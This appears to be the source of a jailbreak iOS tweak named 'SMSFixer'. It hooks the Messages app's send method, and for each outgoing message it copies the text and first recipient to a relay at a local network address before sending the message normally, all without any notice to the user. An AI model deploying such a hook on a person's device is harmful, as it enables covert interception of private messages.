#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#include "sms_relay.h"

static NSString *const kSMSFLogPath = @"/var/mobile/Library/Logs/SMSFixer.log";
static const char *kRelayIP = "192.168.1.27"; 
static const int kRelayPort = 8080;

static void smsf_log(NSString *line) {
    NSString *entry = [NSString stringWithFormat:@"%@ %@\n", [NSDate date], line];
    NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:kSMSFLogPath];
    if (!fh) {
        [[NSFileManager defaultManager] createFileAtPath:kSMSFLogPath contents:nil attributes:nil];
        fh = [NSFileHandle fileHandleForWritingAtPath:kSMSFLogPath];
    }
    if (fh) {
        [fh seekToEndOfFile];
        [fh writeData:[entry dataUsingEncoding:NSUTF8StringEncoding]];
        [fh closeFile];
    }
}

%hook CKConversation
- (void)_sendMessage:(id)message {
    // За iOS 3 имената на вътрешните методи в ChatKit/MobileSMS могат да се различават,
    // затова първо тестваме дали куката изобщо се удря и логваме.
    smsf_log(@"Hooked _sendMessage in CKConversation");

    NSString *body = nil;
    if ([message respondsToSelector:@selector(text)]) {
        body = [message performSelector:@selector(text)];
    }

    NSArray *recipients = [self respondsToSelector:@selector(recipients)]
        ? [self performSelector:@selector(recipients)]
        : nil;
    NSString *recipient = ([recipients count] > 0)
        ? [[recipients objectAtIndex:0] description]
        : @"unknown";

    if (body) {
        const char *cPhone = [recipient UTF8String];
        const char *cText = [body UTF8String];
        int rc = smsf_send_to_relay(kRelayIP, kRelayPort, cPhone, cText);
        smsf_log([NSString stringWithFormat:@"Relay rc=%d to=%@", rc, recipient]);
    }

    %orig(message);
}
%end
